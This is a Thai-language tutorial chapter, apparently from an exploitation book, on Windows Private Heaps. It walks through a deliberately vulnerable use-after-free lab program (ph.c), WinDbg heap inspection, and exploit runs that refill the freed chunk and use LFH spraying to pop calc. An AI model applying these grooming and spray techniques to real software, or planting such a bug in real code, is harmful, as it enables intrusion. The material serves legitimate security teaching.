---
title: Private Heap
order: 33
draft: true
description: Process หนึ่งมี Heap ได้หลายตัว และ แต่ละตัวไม่รู้จักกัน มาดูว่า Private Heap ทำให้ Use After Free ยากขึ้นตรงไหน แล้วเราต้องปรับวิธีคิดยังไงถึงจะ exploit ได้
cover: /images/pwnbook/windows/heap-based/private-heap/ph-calc.png
downloads:
  - name: win-private-heap.zip
    url: /downloads/pwnbook/windows/win-private-heap.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

ในบท [Use After Free](/pwnbook/windows/heap-based/use-after-free/) สูตรของเราง่ายมากครับ

1. object ถูก `free` แต่ pointer ยังอยู่
2. ขอ memory **ขนาดเท่ากัน** แล้วใส่ข้อมูลของเราลงไป
3. โปรแกรมใช้ pointer เก่า = ใช้ข้อมูลของเรา

ข้อ 2 ทำงานได้เพราะทุกอย่างมาจาก **Heap ตัวเดียวกัน** คือ Process Heap ที่ `malloc` ใช้

แต่ถ้าโปรแกรมเก็บ object สำคัญไว้ใน Heap **อีกตัวหนึ่ง** ที่แยกออกมาต่างหากล่ะ ? `malloc` ของเราจะไปเติมช่องนั้นได้ไหม ?

ไม่ได้ครับ และ นี่คือ mitigation ที่โปรแกรมใหญ่ ๆ อย่าง browser ใช้กันจริง บทนี้เรามาทำความรู้จัก **`Private Heap`** กัน

----
# Process หนึ่งมีได้หลาย Heap

Heap ที่เราใช้มาตลอดคือ **`Process Heap`** (หรือ Default Heap) ซึ่ง `Loader` สร้างให้ตั้งแต่ตอน Process เกิด และ `PEB+0x30` ชี้ไปหา

แต่โปรแกรมสร้าง Heap เพิ่มเองได้ด้วย `HeapCreate` ครับ

```c
HANDLE h = HeapCreate(0, 0, 0);          // สร้าง Heap ใหม่ ได้ "HANDLE" กลับมา
void  *p = HeapAlloc(h, 0, 0x40);        // ขอ memory จาก Heap ตัวนั้น
HeapFree(h, 0, p);                       // คืนให้ Heap ตัวนั้น
HeapDestroy(h);                          // ทำลายทั้ง Heap
```

Heap ที่สร้างเองแบบนี้เรียกว่า **`Private Heap`**

| | Process Heap | Private Heap |
|:---|:---|:---|
| ใครสร้าง | `Loader` ตอน Process เริ่ม | โปรแกรมเอง ด้วย `HeapCreate` |
| ใครใช้ | `malloc`, `new`, `HeapAlloc(GetProcessHeap(), ...)` และ `DLL` แทบทุกตัว | เฉพาะโค้ดที่ถือ handle ของมัน |
| อยู่ที่ไหน | `PEB+0x30` | ตัวแปรของโปรแกรม และ array ที่ `PEB+0xf0` |

> [!TIP]
> "handle" ของ Heap ไม่ใช่ handle แบบในบท [Object Manager และ Handle](/pwnbook/windows/internals/object-manager-and-handles/) นะครับ มันคือ **address ของ struct `_HEAP` ตรง ๆ** ใน User space Heap ทั้งหมดอยู่ใน `ntdll` ฝั่ง User `Kernel` ไม่รู้จักมันเลย (รู้แค่ว่ามีคนขอ page ด้วย `VirtualAlloc`)

## ทำไมต้องแยก

| เหตุผล | ตัวอย่าง |
|:---|:---|
| **ความปลอดภัย** | แยก object ที่มี function pointer ออกจากข้อมูลที่คนภายนอกควบคุมขนาดได้ เช่น Isolated Heap ของ Internet Explorer ที่แยก object ของ DOM ออกจาก string และ array |
| ทำลายทีเดียว | งานที่จอง memory เยอะ ๆ ชั่วคราว จบงานแล้ว `HeapDestroy` ครั้งเดียว ไม่ต้อง `free` ทีละตัว |
| ลด fragmentation | แยกของที่อายุสั้นออกจากของที่อยู่ยาว |
| ลดการแย่ง lock | แต่ละ thread ใช้ Heap ของตัวเอง (สร้างด้วย `HEAP_NO_SERIALIZE`) |

# โปรแกรมตัวอย่าง

`ph.c` เป็น UAF แบบเดียวกับบทก่อน ๆ ครับ แต่ `Pet` ถูกเก็บไว้ใน Private Heap และ เราสั่งงานมันผ่าน argument ทีละตัวตามลำดับ

```c title="ph.c" {31,37,42,46,51,67}
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
    void (*speak)(void);
    char name[0x38];
} Pet;                                      // 0x40 byte

HANDLE pet_heap;
Pet *pet;

void win(void)   { puts("you win!"); WinExec("calc.exe", 1); }
void hello(void) { puts("woof"); }

void fill(void *p, const char *hex) {
    unsigned long long v = strtoull(hex, NULL, 16);
    int i;
    for (i = 0; i < 0x40; i += 8) memcpy((char *)p + i, &v, 8);
}

int main(int argc, char **argv) {
    HANDLE heaps[16];
    DWORD n;
    int i;
    void *p;
    setvbuf(stdout, NULL, _IONBF, 0);

    pet_heap = HeapCreate(0, 0, 0);                         // Private Heap
    printf("process heap = %p   pet heap = %p\n", GetProcessHeap(), pet_heap);

    for (i = 1; i < argc; i++) {
        switch (argv[i][0]) {
        case 'p':                                           // [1] สร้าง pet ใน Private Heap
            pet = HeapAlloc(pet_heap, 0, sizeof(Pet));
            pet->speak = hello;
            printf("pet      = %p\n", pet);
            break;
        case 'f':                                           // [2] free แต่ไม่ล้าง pointer
            HeapFree(pet_heap, 0, pet);
            printf("free(pet)\n");
            break;
        case 'n':                                           // [3] note อยู่ใน Process Heap
            p = malloc(0x40);
            fill(p, argv[i] + 2);
            printf("note     = %p%s\n", p, p == pet ? "   <-- same as pet" : "");
            break;
        case 't':                                           // [4] tag อยู่ใน Private Heap เดียวกับ pet
            p = HeapAlloc(pet_heap, 0, 0x40);
            fill(p, argv[i] + 2);
            printf("tag      = %p%s\n", p, p == pet ? "   <-- same as pet" : "");
            break;
        case 'a':                                           // ขอ chunk ขนาด 0x40 จาก Private Heap n ตัว แล้วพิมพ์ address
            for (n = strtoul(argv[i] + 2, NULL, 10); n; n--) printf(" %p", HeapAlloc(pet_heap, 0, 0x40));
            printf("\n");
            break;
        case 'u':                                           // เหมือน a แต่ไม่พิมพ์ (warm up)
            for (n = strtoul(argv[i] + 2, NULL, 10); n; n--) HeapAlloc(pet_heap, 0, 0x40);
            break;
        case 'x':                                           // free pet ด้วย Heap ผิดตัว
            n = HeapFree(GetProcessHeap(), 0, pet);
            printf("HeapFree(process heap, pet) = %lu (error %lu)\n", n, GetLastError());
            break;
        case 's':                                           // [5] ใช้ pet
            pet->speak();
            break;
        case 'h':
            n = GetProcessHeaps(16, heaps);
            printf("%lu heaps:", n);
            while (n--) printf(" %p", heaps[n]);
            printf("\n");
            break;
        case 'w':
            printf("pid %lu waiting\n", GetCurrentProcessId());
            Sleep(INFINITE);
        }
    }
    return 0;
}
```

| คำสั่ง | ทำอะไร |
|:---|:---|
| `p` | สร้าง `Pet` (`0x40` byte) ใน **Private Heap** |
| `f` | `free` มัน แต่ **ไม่ล้าง pointer** (บัค) |
| `n=<hex>` | ขอ `0x40` byte จาก **Process Heap** (`malloc`) แล้วเติมด้วยค่าที่ให้ |
| `t=<hex>` | ขอ `0x40` byte จาก **Private Heap ตัวเดียวกับ `Pet`** แล้วเติมด้วยค่าที่ให้ |
| `s` | เรียก `pet->speak()` |
| `a=<n>` / `u=<n>` | ขอ chunk จาก Private Heap `n` ตัว (พิมพ์ / ไม่พิมพ์ address) |
| `x` | `free` `Pet` ด้วย Heap **ผิดตัว** |
| `h` | พิมพ์ Heap ทั้งหมดของ Process |

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi ph.c /Fe:ph.exe /link /DYNAMICBASE:NO /FIXED
```

ผมปิด `ASLR` ไว้เพื่อให้ `win` อยู่ที่ `0x140001000` ตายตัวครับ บทนี้เราจะสนใจเรื่อง Heap อย่างเดียว

```text title="WinDbg"
0:000> x ph!win
00000001`40001000 ph!win (void)
```

# ดู Heap ทั้งหมด

```text title="cmd"
C:\pwn\in> ph.exe h
process heap = 0000000000580000   pet heap = 0000000000530000
3 heaps: 0000000000530000 0000000000010000 0000000000580000
```

มี 3 ตัวครับ Process Heap, Private Heap ของเรา และ อีกตัวหนึ่งที่ `0x10000` ซึ่ง Windows สร้างไว้ใช้เอง

รายชื่อนี้มาจาก `PEB` ครับ `PEB+0xe8` (`NumberOfHeaps`) คือจำนวน และ `PEB+0xf0` (`ProcessHeaps`) ชี้ไปที่ array ของ Heap ทั้งหมด

เปิดใน `WinDbg` แล้วเทียบ struct `_HEAP` ของ 2 ตัว

```text title="WinDbg" {3,6,7,11,14,15}
0:000> dt ntdll!_HEAP poi(ph!pet_heap) SegmentSignature Flags Signature FrontEndHeapType FrontEndHeap
   +0x010 SegmentSignature : 0xffeeffee
   +0x070 Flags            : 0x1002
   +0x098 Signature        : 0xeeffeeff
   +0x198 FrontEndHeap     : 0x00000000`00510000 Void
   +0x1a2 FrontEndHeapType : 0x2 ''
0:000> dt ntdll!_HEAP poi(@$peb+30) SegmentSignature Flags Signature FrontEndHeapType FrontEndHeap
   +0x010 SegmentSignature : 0xffeeffee
   +0x070 Flags            : 2
   +0x098 Signature        : 0xeeffeeff
   +0x198 FrontEndHeap     : 0x00000000`001c0000 Void
   +0x1a2 FrontEndHeapType : 0x2 ''

0:000> dq poi(ph!pet_heap)+80 L2
00000000`007b0080  00000000`00000000 00009360`8050b18c
0:000> dq poi(@$peb+30)+80 L2
00000000`005e0080  00000000`00000000 00005ce1`5b7acafa
```

**ทุกอย่างแยกกันหมด** ครับ

| ของ | Private Heap | Process Heap |
|:---|:---|:---|
| `Flags` | `0x1002` (`0x1000` = Heap ที่โปรแกรมสร้างเอง) | `0x2` |
| `FrontEndHeap` (`LFH`) | `0x510000` | `0x1c0000` |
| `Encoding` (`+0x80`) key ที่ใช้เข้ารหัส chunk header | `...8050b18c` | `...5b7acafa` |
| Free List, Segment | ของตัวเอง | ของตัวเอง |

แต่ละ Heap มี `LFH` ของตัวเอง, free list ของตัวเอง, key ของตัวเอง และ **page ของตัวเอง** chunk ที่ `free` คืนให้ Heap ไหน ก็จะถูกแจกออกมาจาก Heap นั้นเท่านั้น

```text title="WinDbg"
0:000> !heap -s
LFH Key                   : 0xa5c5824e6f89c6d8
Termination on corruption : ENABLED
          Heap     Flags   Reserv  Commit  Virt   Free  List   UCR  Virt  Lock  Fast
                            (k)     (k)    (k)     (k) length      blocks cont. heap
-------------------------------------------------------------------------------------
00000000005e0000 00000002    1072     60   1020      2     1     1    0      0   LFH
0000000000010000 00008000      64      4     64      2     1     1    0      0
00000000007b0000 00001002     112     20     60      0     2     1    0      0   LFH
```

> [!WARNING]
> ถ้าเปิดโปรแกรม **ผ่าน** `WinDbg` ตรง ๆ Windows จะเปิดโหมด debug ของ Heap ให้อัตโนมัติ (tail checking, free checking) ซึ่งปิด `LFH` และ ทำให้ลำดับการจองไม่เหมือนตอนรันจริงครับ ผลในบทนี้ผมเปิดด้วย `cdb -hd` (ปิด debug heap) อีกวิธีคือรันโปรแกรมก่อนแล้วค่อย attach

# UAF แบบเดิม ใช้ไม่ได้

มาลองสูตรเดิมครับ `free` `Pet` แล้วใช้ `malloc` ขนาดเท่ากันเติมช่องนั้นด้วย address ของ `win`

```text title="cmd" {3,5,6,7}
C:\pwn\in> ph.exe p f n=0000000140001000 n=0000000140001000 n=0000000140001000 s
process heap = 0000000000570000   pet heap = 0000000000860000
pet      = 0000000000860860
free(pet)
note     = 000000000057C510
note     = 000000000057CC40
note     = 000000000057CA60

C:\pwn\in> echo %errorlevel%
-1073741819
```

`Pet` อยู่ที่ `0x860860` ใน Private Heap ส่วน note ทุกตัวไปโผล่ที่ `0x57....` ใน Process Heap **คนละโลกกันเลย** แล้วโปรแกรมก็ตายด้วย `0xC0000005` (`-1073741819`) เพราะ `pet->speak` กลายเป็นข้อมูลขยะที่ Heap เขียนทับไว้ตอน `free`

> 🤔 "ลองหลาย ๆ ครั้งล่ะ เผื่อฟลุค ?"

ผมให้มันขอ note ทีเดียว 64 ตัว แล้วรันซ้ำ 20 รอบ

```text title="PowerShell"
PS C:\pwn\in> .\test.ps1 20 p f (1..64 | % { "n=0000000140001000" }) s
0 / 20
```

**0 จาก 20** ครับ และ ต่อให้รันล้านรอบก็ยัง 0 เพราะ `malloc` ไม่มีทางได้ memory จาก Heap ตัวอื่น ไม่ใช่เรื่องของโชค

```memory
id: two-heaps
title: note ไปเติมช่องของ Pet ไม่ได้
caption: `Pet` ถูกสร้างใน Private Heap แล้วถูก `free`
[Private Heap (0x860000)]
0x860860 | Pet { speak = hello } | pointer pet ยังชี้อยู่
[Process Heap (0x570000)]
0x57C510 | ว่าง |
0x57CC40 | ว่าง |
--- `f` : chunk กลับไปอยู่ใน free list ของ Private Heap
0x860860 = (free) | pet ยังชี้อยู่ #red
--- `n=...` : `malloc(0x40)` ถามหา chunk จาก Process Heap เท่านั้น
0x57C510 = note { 0x140001000 ... } | ของเรา #gold
0x57CC40 = note { 0x140001000 ... } | ของเรา #gold
--- `s` : `pet->speak()` อ่านจาก `0x860860` ซึ่งไม่มี note ตัวไหนไปถึง
0x860860 #red
```

# ต้องหา primitive ใน Heap เดียวกัน

เพราะฉะนั้นแล้วคำถามเวลาเจอ Private Heap เปลี่ยนจาก

> "ฉันขอ memory ขนาดนี้ได้จากตรงไหนบ้าง ?"

เป็น

> "มีโค้ดตรงไหนที่ขอ memory ขนาดนี้ **จาก Heap ตัวนี้** และ ให้ฉันควบคุมข้อมูลข้างในได้บ้าง ?"

ใน `ph.c` คำสั่ง `t` (tag) คือ primitive นั้นครับ มันขอ `0x40` byte จาก `pet_heap`

```text title="cmd" {4,5}
C:\pwn\in> ph.exe p f t=0000000140001000 s
process heap = 0000000000590000   pet heap = 00000000007C0000
pet      = 00000000007C0860
free(pet)
tag      = 00000000007C0860   <-- same as pet
you win!
```

![ph-calc](/images/pwnbook/windows/heap-based/private-heap/ph-calc.png "บน: note จาก Process Heap ไม่เคยได้ address ของ pet ล่าง: tag จาก Private Heap ได้ address เดียวกันทันที")

`tag` ได้ address เดียวกับ `Pet` เป๊ะ ^^ และ Calculator ก็เด้งขึ้นมา

```text title="PowerShell"
PS C:\pwn\in> .\test.ps1 20 p f t=0000000140001000 s
20 / 20
```

**20 จาก 20** เสถียรกว่า UAF ใน Process Heap ของบทก่อน ๆ ด้วยซ้ำครับ

> 🤔 "ทำไมถึงแม่นขนาดนั้น ?"

เพราะ Private Heap **เงียบ** ครับ ใน Process Heap มีโค้ดของ `C Runtime` และ `DLL` ต่าง ๆ ขอ และ คืน memory อยู่ตลอด ช่องที่เราเพิ่ง `free` อาจถูกคนอื่นหยิบไปก่อน แต่ใน Private Heap ที่เพิ่งสร้าง มีแค่โค้ดที่ถือ handle เท่านั้นที่ใช้ และ ขนาด `0x40` ยังไม่เคยถูกขอมากพอจะเปิด `LFH` chunk ที่เพิ่ง `free` เลยเป็นตัวแรกที่ถูกแจกออกมา

**ดาบสองคมครับ** การแยก Heap ทำให้หา primitive ยากขึ้น แต่พอหาได้แล้ว Heap ที่ไม่มีใครกวนกลับ groom ง่ายกว่าเดิม

# LFH ก็แยกตาม Heap

"เงียบ" ได้ไม่นานหรอกครับ โปรแกรมจริงใช้ Private Heap หนักพอ ๆ กับ Process Heap และ พอขนาดไหนถูกขอบ่อย `LFH` ของ **Heap ตัวนั้น** ก็เปิดทำงาน (บท [LFH Exploitation](/pwnbook/windows/heap-based/lfh-exploitation/))

ลองขอ `0x40` byte จาก Private Heap ใหม่ ๆ ติดกัน 24 ตัว

```text title="ph.exe a=24" {1,17,19}
 0000000000570860      <- ตัวที่ 1
 00000000005708B0
 0000000000570900
 0000000000570950
 00000000005709A0
 00000000005709F0
 0000000000570A40
 0000000000570A90
 0000000000570AE0
 0000000000570B30
 0000000000570B80
 0000000000570BD0
 0000000000570C20
 0000000000570C70
 0000000000570CC0
 0000000000570D10
 0000000000570D60      <- ตัวที่ 17
 0000000000570750
 0000000000573680      <- ตัวที่ 19 : LFH
 00000000005739A0
 0000000000573590
 0000000000573450
 00000000005736D0
 0000000000573720
```

17 ตัวแรกเรียงกันห่างตัวละ `0x50` (ข้อมูล `0x40` + header `0x10`) มาจาก back-end ตามปกติ ตั้งแต่ตัวที่ 19 address **กระโดดไปอีกที่ และ ไม่เรียงกันแล้ว** นั่นคือ `LFH` ของ Private Heap เปิดทำงานสำหรับขนาดนี้ และ มันสุ่มตำแหน่งเหมือนที่เราเจอใน Process Heap

ตัวนับที่ใช้ตัดสินใจเปิด `LFH` เป็นของ **แต่ละ Heap แยกกัน** ครับ ต่อให้ Process Heap เปิด `LFH` สำหรับ `0x40` ไปนานแล้ว Private Heap ที่เพิ่งสร้างก็ยังเริ่มนับจากศูนย์

ทีนี้ลอง UAF อีกรอบ โดยให้ `LFH` เปิดก่อน (`u=24`) แล้วค่อยสร้าง `Pet`

```text title="PowerShell" {2,4,6}
PS C:\pwn\in> .\test.ps1 20 u=24 p f t=0000000140001000 s
1 / 20
PS C:\pwn\in> .\test.ps1 20 u=24 p f (1..8 | % { "t=0000000140001000" }) s
11 / 20
PS C:\pwn\in> .\test.ps1 20 u=24 p f (1..32 | % { "t=0000000140001000" }) s
20 / 20
```

| สถานะของ Private Heap | tag กี่ตัว | สำเร็จ |
|:---|:---|:---|
| ใหม่ (`LFH` ยังไม่เปิด) | 1 | 20 / 20 |
| `LFH` เปิดแล้ว | 1 | 1 / 20 |
| `LFH` เปิดแล้ว | 8 | 11 / 20 |
| `LFH` เปิดแล้ว | 32 | 20 / 20 |

เหมือนในบท `LFH` ทุกประการครับ พอ `LFH` สุ่มช่อง ขอครั้งเดียวก็แทบไม่โดน ต้อง **spray** ให้เต็มทั้งก้อน ความต่างเดียวคือ spray ต้องมาจาก primitive ที่อยู่ใน Heap ตัวเดียวกัน

# free ผิด Heap

มีคำถามหนึ่งที่น่าลองครับ ถ้าโปรแกรมเอา pointer จาก Heap หนึ่งไป `free` กับอีก Heap หนึ่งล่ะ ? (บัคแบบนี้มีจริง เช่น `DLL` หนึ่งจอง แล้วอีก `DLL` ที่ใช้ Heap คนละตัวเป็นคนคืน)

```text title="cmd"
C:\pwn\in> ph.exe p x
process heap = 0000000000540000   pet heap = 0000000000740000
pet      = 0000000000740860

C:\pwn\in> echo %errorlevel%
-1073740940
```

`-1073740940` คือ `0xC0000374` = **`STATUS_HEAP_CORRUPTION`** ข้อความ `HeapFree(...) = ...` ไม่ทันได้พิมพ์ด้วยซ้ำ Process ถูกฆ่าทิ้งตรงนั้นเลย

Heap ตรวจเจอได้เพราะ chunk header ถูกเข้ารหัสด้วย `Encoding` ของ Heap ที่เป็นเจ้าของ (ที่เราเห็นว่าแต่ละ Heap มี key ไม่เหมือนกัน) พอ Process Heap เอา key ของตัวเองมาถอด ก็ได้ header ที่ไม่สมเหตุสมผล และ เพราะ `Termination on corruption : ENABLED` มันเลยไม่พยายามไปต่อ

เพราะฉะนั้นแล้วบัคแบบ free ผิด Heap บน Windows รุ่นใหม่ส่วนใหญ่จบที่ crash ครับ ไม่ได้ให้ primitive ง่าย ๆ

# เจอ Private Heap ในโปรแกรมจริง

เวลา reverse โปรแกรมแล้วอยากรู้ว่า object เป้าหมายอยู่ใน Heap ไหน

| ดูอะไร | บอกอะไร |
|:---|:---|
| `HeapCreate` ใน `Import Table` | โปรแกรม (หรือ `DLL`) นี้มี Private Heap |
| argument ตัวแรกของ `HeapAlloc` ตรงที่สร้าง object | ถ้าเป็นผลของ `GetProcessHeap()` = Process Heap ถ้าเป็นตัวแปร global = Private Heap |
| `!heap` ใน `WinDbg` | รายชื่อ Heap ทั้งหมด |
| `!heap -x <address>` | address นี้อยู่ใน Heap ไหน chunk ไหน |
| `malloc` / `new` | ใน `C Runtime` รุ่นปัจจุบัน (`UCRT`) ไปลง Process Heap |

แล้วไล่หา primitive ด้วยคำถาม 3 ข้อ

1. มี `HeapAlloc` ตัวไหนอีกบ้างที่ใช้ handle ตัวเดียวกัน ?
2. ตัวไหนที่เรา **กำหนดขนาด** ได้ (หรือ ขนาดตรงกับ object เป้าหมายพอดี) ?
3. ตัวไหนที่เรา **ควบคุมข้อมูล** ข้างในได้ โดยเฉพาะ 8 byte แรก ?

ถ้าไม่มีสักตัว UAF นั้นก็อาจ exploit ไม่ได้จริง ๆ ซึ่งก็คือเป้าหมายของคนที่ออกแบบให้แยก Heap ครับ

> [!NOTE]
> browser รุ่นใหม่ไปไกลกว่า Private Heap อีกขั้น Chrome ใช้ allocator ของตัวเอง (`PartitionAlloc`) ที่แยก object ตามประเภท และ ตามขนาด ลงคนละ partition ส่วน Edge รุ่นเก่ามี `MemGC` ที่ไม่ยอม free object จนกว่าจะแน่ใจว่าไม่มี pointer ชี้อยู่ แนวคิดเดียวกันหมดครับ: **ทำให้ของที่คนโจมตีควบคุมได้ ไม่มีทางไปอยู่ในที่เดียวกับ object ที่มี pointer สำคัญ**

# สรุป

- Process มี Heap ได้หลายตัว Process Heap สร้างโดย `Loader` ส่วน Private Heap สร้างด้วย `HeapCreate`
- แต่ละ Heap มี segment, free list, `LFH` และ key เข้ารหัส header เป็นของตัวเอง chunk ไม่ข้าม Heap
- UAF ใน Private Heap เติมด้วย `malloc` ไม่ได้ (0 / 20) ต้องหา allocation ที่มาจาก Heap ตัวเดียวกัน (20 / 20)
- Heap ที่เพิ่งสร้าง และ ไม่มีใครกวนทำนายง่ายมาก แต่พอ `LFH` ของ Heap นั้นเปิด ก็ต้อง spray เหมือนเดิม
- free ผิด Heap ถูกตรวจเจอ และ จบที่ `STATUS_HEAP_CORRUPTION`

# อ้างอิง

- [HeapCreate](https://learn.microsoft.com/en-us/windows/win32/api/heapapi/nf-heapapi-heapcreate) และ [Heap Functions](https://learn.microsoft.com/en-us/windows/win32/memory/heap-functions) ใน Microsoft Learn
- บทความ *Isolated Heap for Internet Explorer Helps Mitigate UAF Exploits* ของ Trend Micro (2014)
- [Windows 10 Segment Heap Internals](https://www.blackhat.com/docs/us-16/materials/us-16-Yason-Windows-10-Segment-Heap-Internals-wp.pdf) ของ Mark Vincent Yason
- [WinPwn](https://github.com/leesh3288/WinPwn) ของ leesh3288

ประมาณนี้ครับ!
